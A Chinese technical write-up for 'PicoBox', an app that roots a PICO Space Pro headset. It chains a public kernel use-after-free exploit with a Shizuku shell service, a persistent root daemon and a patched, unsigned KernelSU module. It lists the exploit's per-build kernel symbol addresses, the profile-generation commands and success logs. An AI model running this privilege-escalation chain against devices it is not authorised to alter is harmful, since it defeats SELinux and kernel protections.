# PicoBox 技术说明

本文记录 PicoBox 的实现原理、per-build 数据的生成方式、以及在本机（PICO Space Pro
`B3110 / swan`）上实际验证的结果与踩坑，方便后续固件适配或二次开发。

- 目标设备：PICO Space Pro，型号 `B3110`，代号 `swan`，Android 16 (SDK 36)，PICO OS 6
- 内核：`6.12.58-android16-6-maybe-dirty-4k`（GKI KMI `android16-6.12`，4K 页）
- 固件：`20261205033947`（6.4.0，`202612050408-RELEASE-user-swan-b19391`）
- 构建类型：`user`，`ro.debuggable=0`，SELinux enforcing，AVB green / bootloader locked
  （`get_unlock_ability=0`，无法解锁、无法刷 boot）

---

## 1. 总体设计

PicoBox 的 UI 进程是普通不可信应用（uid 10xxx），**自身没有任何特权**。它需要两种能力：

| 能力 | 实现 |
|---|---|
| 以 shell（uid 2000，`u:r:shell:s0`）身份执行命令 | Shizuku **user service**（独立 `app_process`，daemon 模式） |
| 以 root（uid 0）身份执行命令 | ① CVE-2026-99491 提权后常驻的 `pbd` root daemon；② KernelSU `su` |

为什么必须是 shell/root：CVE-2026-99491 需要访问 `/dev/uhid`（`crw-rw---- uhid uhid`，
shell 在 gid 3011）和 tracefs（gid 3012 readtracefs），普通应用 uid 没有这些 group；
同时把 payload 写到 `/data/local/tmp` 并执行也只允许 shell/root。

```
┌──────────────────────────── PicoBox (uid 10xxx, untrusted_app) ───────────────────────────┐
│ MainActivity / RootController / KsuController                                              │
│   │ AIDL IPicoShell (bindUserService)                                                      │
│   ▼                                                                                        │
│ PicoShellService ── 由 Shizuku server 实例化于独立 app_process（uid 2000, u:r:shell:s0）     │
│   │  exec("sh -c …")，读 stdout/stderr 回传                                                 │
├───┼────────────────────────────────────────────────────────────────────────────────────────┤
│   │ 1) 部署 payload → /data/local/tmp/cve99491                                              │
│   │ 2) exp --mode=real_cred …（获得 uid0/全 caps，shell domain）                             │
│   │      └─ 收尾 exec: pbd serve @picobox-pbd  → root daemon（只接受 uid 0/2000 连接）       │
│   │ 3) exp --mode=real_cred --ksu …                                                         │
│   │      └─ 从 KernelSU 管理器 APK 提取 ksud + kernelsu.ko                                  │
│   │         ko_patch：未定义符号→本机 vmlinux 符号地址、vermagic→本机 release、                │
│   │         patch track_throne / noenforce → finit_module(allow_shell=1)                    │
│   │         → /data/adb/ksud install / su 软链 → u:r:ksu:s0                                 │
└────────────────────────────────────────────────────────────────────────────────────────────┘
```

### 1.1 Shizuku 执行通道

Shizuku v13 的路径：

1. 主机运行 Shizuku APK 自带的 starter（`<nativeLibraryDir>/lib/arm64/libshizuku.so`），
   它在 shell（uid 2000）下 fork `app_process` 起 `shizuku_server`，server 的 PPID 变 1；
   **v13.6 没有 `start.sh`**，网上旧教程的
   `adb shell sh /storage/emulated/0/Android/data/moe.shizuku.privileged.api/start.sh` 已不存在。
2. 应用 manifest 声明 `ShizukuProvider`（authority `${applicationId}.shizuku`，
   `android:permission="android.permission.INTERACT_ACROSS_USERS_FULL"`）、
   `uses-permission moe.shizuku.manager.permission.API_V23` 和
   `meta-data moe.shizuku.client.V3_SUPPORT=true`；启动后通过 provider 收到 server binder。
3. 客户端权限有两层：Android runtime permission（`pm grant` 可给）+ Shizuku 自己的
   `allowed` 标记（存在 `/data/user_de/0/com.android.shell/shizuku.json`，mode 0666，
   `flags` bit2=allowed）。**只做 pm grant 不够**，server 在启动时读取该 json。
   `host/setup.sh` 的做法：合并写入 `{"uid":<app uid>,"flags":2,"packages":["com.dounx.picobox"]}`
   然后重启 server。
4. `Shizuku.bindUserService(UserServiceArgs, ServiceConnection)` 启动 user service。该类
   需要有公开无参/`Context` 构造、继承 AIDL `Stub`，并在 manifest 注册 `<service>`。
   AIDL 里保留事务号 `destroy() = 16777114`，另有业务方法 `exec(cmd, timeoutSec)`。

实测该 user service 进程的身份与 `adb shell` 完全一致：
`uid=2000(shell)`、`context=u:r:shell:s0`、groups 含 `3011(uhid)`、`3012(readtracefs)`；
`/dev/uhid` 可 open、`/sys/kernel/tracing/trace_pipe` 可读，且屏幕休眠时也工作。

> Shizuku 绑定方式不使用已私有化/废弃的 `Shizuku.newProcess`；后者对应的 AIDL
> `IShizukuService.newProcess` 仍可用，但 PicoBox 选择官方推荐的 user service 通道。

### 1.2 root daemon `pbd`

exploit 的 `real_cred` 模式终态是「进程自己 exec `/system/bin/sh`」，root 只活在那个进程里。
PicoBox 使用打过补丁的 `exp_cmd`：root 后若存在环境变量 `CVE99491_CMD` 就执行它，于是：

```
exp --mode=real_cred --profile ./profile.json
  CVE99491_CMD='/data/local/tmp/cve99491/pbd serve @picobox-pbd'
```

`pbd` 内做双 fork + setsid 转 daemon，继承 exploit 的伪造 cred（uid 0、全 caps），
之后通过本地 socket 接受命令，**不需要再次触发 UAF**。

选择 **abstract UNIX socket**（`@picobox-pbd`）而不是文件 socket 的原因：实测在
`/data/local/tmp`（及其子目录）里 `bind()` 文件 socket 会被拒绝（`EACCES`，shell domain），
abstract 命名空间不受文件系统/SELinux 路径限制。
协议：`u32 len + cmd` 请求；响应为若干 `u32 len + data` 帧、`u32 0` 结束帧、`u32 exit status`。
daemon 用 `SO_PEERCRED` 只放行 uid 0/2000，单条命令默认 300 s 超时。
用法：`pbd serve|ping|exec|stop`。

---

## 2. 漏洞与 exploit

- CVE-2026-99491：`drivers/hid/wacom_wac.c` 兄弟 `touch_input` UAF（6.12 上游修复
  `ef32877368a7`，回移 `1178927ffa54`，6.12.117+ 已修）；本机 6.12.58 未修。
- 公开 exploit：`woshigenm/CVE-2026-99491-FANXIAOCHAO`（GPL-2.0-only），支持
  `--mode=real_cred|tracefs|no-tracefs` 与 `--ksu`。默认 `real_cred`：
  anchor 读（CVE-2026-98499）→ oracle 验证的 pad 回收 → uinput 承载的 fake chain →
  用 `init_cred` 伪造 cred → `setcon` 到 shell 域。
- 需要的 per-build 数据（`profile.json`）：8 个内核符号地址、KCFI 哈希、BTF 结构偏移、
  spray 参数等，全部由 `scripts/adapt.py` 从 **vmlinux.elf + BTF + config** 推导。
- 概率性：`oracle miss`/`bootstrap fire failed` 会写 `PARKED`（内容=当前 boot_id），
  本 boot 不再尝试；错配 profile 会导致 CFI panic（实测 6.3.1 内核套 6.4.0 profile 会
  `kernel_panic,oops_-_cfi:_fatal_exception`）。因此 PicoBox 在执行前强制校验
  `uname -r == profile.release`。

### 2.1 profile 是怎么来的（6.4.0 实测流程）

```bash
# 1) 官方完整 OTA（12.6GB zip，SignApk 签名，内含 payload.bin）
unzip 6.4.0-...-user-swan-b19391-...zip payload.bin
payload_dumper payload.bin --out out --partitions boot,init_boot,vendor_boot

# 2) boot.img (header v4) → 偏移 4096 处的 raw arm64 Image
python3 - <<'PY'   # kernel_size = u32@8
d=open('out/boot.img','rb').read(8192); ks=int.from_bytes(d[8:12],'little')
open('out/Image','wb').write(open('out/boot.img','rb').read()[4096:4096+ks])
PY

# 3) kallsyms → ELF 符号表（130,708 个符号）
vmlinux-to-elf out/Image out/vmlinux.elf

# 4) 从 Image 里抽内嵌 BTF（magic 0xeb9f，偏移 0x1a35730，约 6.7MB）
#    以及内嵌 config（IKCFG_ST…IKCFG_ED，gzip，约 216KB）

# 5) 生成 profile（全部字段 VERIFIED）
python3 /tmp/cve99491/scripts/adapt.py \
  --vmlinux out/vmlinux.elf --btf out/btf.bin --config out/config \
  --release 6.12.58-android16-6-maybe-dirty-4k \
  --profile payload/profile.json --out out/adapt
```

关键字段（本机）：`sym_init_cred=0xffffffc0825c3828`、
`sym_selinux_state=0xffffffc082c35c48`、`sym_uhid_worker=0xffffffc080ec232c`、
`cred_site_low21=0x199160`（`prepare_creds+0x28`）、`input_dev_size=1592`、
`kcfi_handle_events=0xb87c5ccb`、`kcfi_handler_event=0x76675260`。

> 注意：`timer-extract`（CVE-2026-98260，POSIX timer UAF）在本机内核上失败
> （LTO/MLGO 把 `do_timer_create` 里的 `kmem_cache_alloc(posix_timers_cache)` 调用点优化掉了），
> 所以最终用的是 CVE-2026-99491。

### 2.2 KernelSU LKM 的适配

KernelSU v3.3.1 官方 release 提供预编译 LKM，其中
`lkm-aarch64-android16-6.12_kernelsu.ko` 对应本机 GKI KMI `android16-6.12`，
其 `vermagic` 是 `6.12.76-4k SMP preempt mod_unload modversions aarch64`。

设备上 KernelSU 管理器 APK（`me.weishu.kernelsu` v3.3.1）的 `lib/arm64-v8a/libksud.so`
内含 `android16-6.12_kernelsu.ko`；exploit 的 `--ksu`：

1. `pm path me.weishu.kernelsu` 找到 manager APK；
2. `ksud debug extract-binary android16-6.12_kernelsu.ko ./kernelsu.ko` 抽出 LKM + `ksud`；
3. `ko_patch` 处理 LKM：
   - 把 225 个 `SHN_UNDEF` 符号 + `init_cred` 按 **ko-syms 表**（本机 vmlinux 的 link-time 地址）
     改写为 `SHN_ABS` 绝对地址（加载时由 patch 传入的 KASLR slide 修正）；
   - patch `track_throne` / `setenforce` 调用；
   - 把 `.modinfo` 的 `vermagic` 重写成目标机 release（保留原 modversions/preempt 后缀）；
4. `finit_module(fd, "allow_shell=1", 0)`（本机 `CONFIG_MODULE_SIG_FORCE` 未开，
   只开 `CONFIG_MODULE_SIG=y`，因此未签名模块可加载；同一 KMI 的 `module_layout` CRC 一致，
   其余符号已成绝对地址不再走 CRC 校验）；
5. `ksud install` + `/data/adb/ksu/bin/{su,ksud}` 软链 + feature 设置，最后恢复 SELinux enforcing。

**ko-syms 表**：`tools/gen-ko-syms.py` 从 LKM 的 `.symtab` 收集未定义符号，用 `nm`
在 `vmlinux.elf` 里查地址，输出 `# format:1 / # kernel_release: … / # symbol_count: N`
的纯文本。本机结果：226 个符号、MISSING=0、`finit_module=0`、`[+] ksu ready`、
`su -c id` → `uid=0 u:r:ksu:s0`。

---

## 3. per-build 数据再生成

新固件发布后执行：

```bash
./tools/regenerate-payload.sh --ota <new-swan-ota.zip>
./build.sh
```

依赖：`payload_dumper`、`vmlinux-to-elf`、`pyelftools`、`nm`；exploit 源码 checkout
（默认 `/tmp/cve99491`，可用 `--cve-repo`）。脚本输出：

- `payload/profile.json`：`adapt.py` 推导，全部字段 VERIFIED（脚本会跑 `--validate`）；
- `payload/ko-syms.txt`：由 vmlinux.elf + 官方 `lkm-aarch64-android16-6.12_kernelsu.ko` 生成。

`payload/exp`（exploit 二进制）是通用的，不需要重编；它通过 `--profile` 读取 per-build 数据。
`payload/kernelsu.apk` / `payload/shizuku.apk` 也无需改变（除非要升级版本）。

---

## 4. 应用实现要点

| 文件 | 作用 |
|---|---|
| `MainActivity.java` | 程序化 UI（无 XML 资源）；按钮与主机指令（`--es cmd ...`）共用同一套动作 |
| `ShizukuShell.java` | Shizuku binder/权限状态、`bindUserService` 绑定、阻塞式 `exec()`、断线重试 |
| `PicoShellService.java` | 跑在 shell 进程的 user service：`ProcessBuilder("/system/bin/sh","-c",cmd)` 并收集输出 |
| `IPicoShell.aidl` | 事务号：`destroy=16777114`、`exec=1`、`uid=2`、`version=3` |
| `Deploy.java` | assets → app 外部目录 → （shell）`cp` 到 `/data/local/tmp/cve99491`，md5 校验；顺手清理旧 boot 的 PARKED |
| `RootController.java` | profile/内核一致性校验、PARKED（按 boot_id 判断是否本 boot）、启动 pbd、root 命令路由（KSU su 优先，其次 pbd） |
| `KsuController.java` | `pm list packages` / `pm install -r -d` 管理 KernelSU 管理器 |

几个关键设计：

- **assets 无法直接执行**：Android 10+ 禁止 app 数据目录执行文件；因此把 `exp`/`pbd`
  先写到 app 外部文件目录，再由 shell `cp` 到 `/data/local/tmp` 并 `chmod 755`。
- **PARKED 语义**：文件内容是失败时的 `boot_id`。跨 boot 的旧 PARKED 不代表本 boot 失败，
  app 会按 boot_id 对比后自动清理；同一 boot 内则拒绝再次触发（避免二次 UAF 风险）。
- **一次 boot 一次 exploit**：临时 Root 与 KernelSU 二选一；拿到 pbd/KSU 后 PARKED 的存在是
  正常现象，UI 会区分显示。
- **无 Gradle 构建**：`aapt2 link`（`-A assets`）→ `javac`（android.jar + Shizuku jars）→
  `d8`（含 Shizuku 预编译类）→ zip classes.dex → `zipalign` → `apksigner`（debug keystore）。
  Shizuku 客户端 API 类由 `third_party/shizuku-api` 源码在构建时编译（MIT）。

---

## 5. 实测记录

### 5.1 临时 Root（PicoBox UI/主机指令触发）

```
[+] oracle hit: target slot reclaimed by our skb (depth 64)
...
[+] forged cred 0xffffff8a10930c0e (usage 0x70000000)
[*] swap 1: uid=0 gid=0
[+] cred == real_cred (cap_effective=0x1ffffffffff)
[*] setcon rc=12 errno=14  attr/current='u:r:shell:s0'
[+] armed holder pid 12829
[+] exec sh in place (cred == real_cred)
[+] 临时 Root daemon 已就绪 (pbd/1.0 uid=0 pid=10818)
```

验证：`pbd exec @picobox-pbd 'id; getenforce'` → `uid=0(root) … context=u:r:shell:s0`、
`Enforcing`。耗时约 10 s（含部署）。

### 5.2 KernelSU（PicoBox「加载 KernelSU」）

```
[ksu] manager apk via pm: /data/app/.../me.weishu.kernelsu-.../base.apk
[ksu] extract android16-6.12_kernelsu.ko (...)
TRACK_THRONE=patched track=0x6018 adrp=0x6058 ldr=0x605c rd=x0
NOENFORCE=patched count=1
PATCHED=226 MISSING=0 TABLE=226 VERMAGIC=6.12.58-android16-6-maybe-dirty-4k SMP preempt mod_unload modversions aarch64
[ksu] finit_module=0 errno=0
[ksu] module live, userspace failures=0 enforce=1
[+] ksu ready
```

验证：`su -c id` → `uid=0(root) … context=u:r:ksu:s0`；`/proc/modules` 可见 `kernelsu`；
KernelSU 管理器显示「工作中」。PicoBox 的 Root 命令随后自动走 `su -c`。
完整日志见 [evidence/app-ksu-load.log](evidence/app-ksu-load.log) 与
[evidence/ksu-late-load-success.log](evidence/ksu-late-load-success.log)。

### 5.3 时间与稳定性

- exploit 成功一次约 10 s；失败（oracle miss）→ 重启 → 重试。
- 本机在 6.4.0 上共验证：临时 Root 成功（一次尝试）、KernelSU 成功（一次尝试）。
- 6.3.1 内核套 6.4.0 profile 曾稳定 panic 重启（CFI），说明 per-build 数据必须匹配。

---

## 6. 已知限制

1. 无法持久化：bootloader `get_unlock_ability=0`、AVB 校验、`ro.boot.flash.locked=1`，
   既不能解锁也不能刷 boot；任何「永久 root」都需要 ABL 层解锁，不可行。
2. root 的 SELinux 域仍是 `u:r:shell:s0`：uid 0 + 全 caps，但受 SELinux 策略限制
   （例如 `/proc/kallsyms` 仍不可读）；KernelSU 加载后 `su` 才是 `u:r:ksu:s0`。
3. Shizuku server 每个 boot 需要主机重启一次（除非用户走无线调试手动激活）。
4. 新固件必须重新生成 profile/ko-syms；错配会 panic。
5. 企业版激活（ToB）无法本地解锁：服务端 license + TEE BSK 证书 + bootloader
   `ro.boot.bsk.status` 决定，临时 root 也无法伪造。

## 7. 安全边界

- `pbd` 只在本地 abstract socket 上服务，并校验对端 uid ∈ {0, 2000}；socket 无文件路径，
  其他应用无法通过路径发现，且即便知道名字也因 uid 不符被拒绝。
- PicoBox 不做任何持久化写入（不写 `boot`/`system`/`vendor`/`recovery`/`vbmeta`）；
  `/data/local/tmp` 下的 payload 重启后仍在但不会自启。
- 所有 Shizuku 授权只写入 Shizuku 自己的配置文件，可用重启 server / 删除条目撤销。

## 8. 参考资料

- CVE-2026-99491 exploit：https://github.com/woshigenm/CVE-2026-99491-FANXIAOCHAO
- KernelSU：https://github.com/tiann/KernelSU
- Shizuku / Shizuku-API：https://github.com/RikkaApps/Shizuku · https://github.com/RikkaApps/Shizuku-API
- vmlinux-to-elf：https://github.com/marin-m/vmlinux-to-ELF
- payload_dumper：https://github.com/vm03/payload_dumper
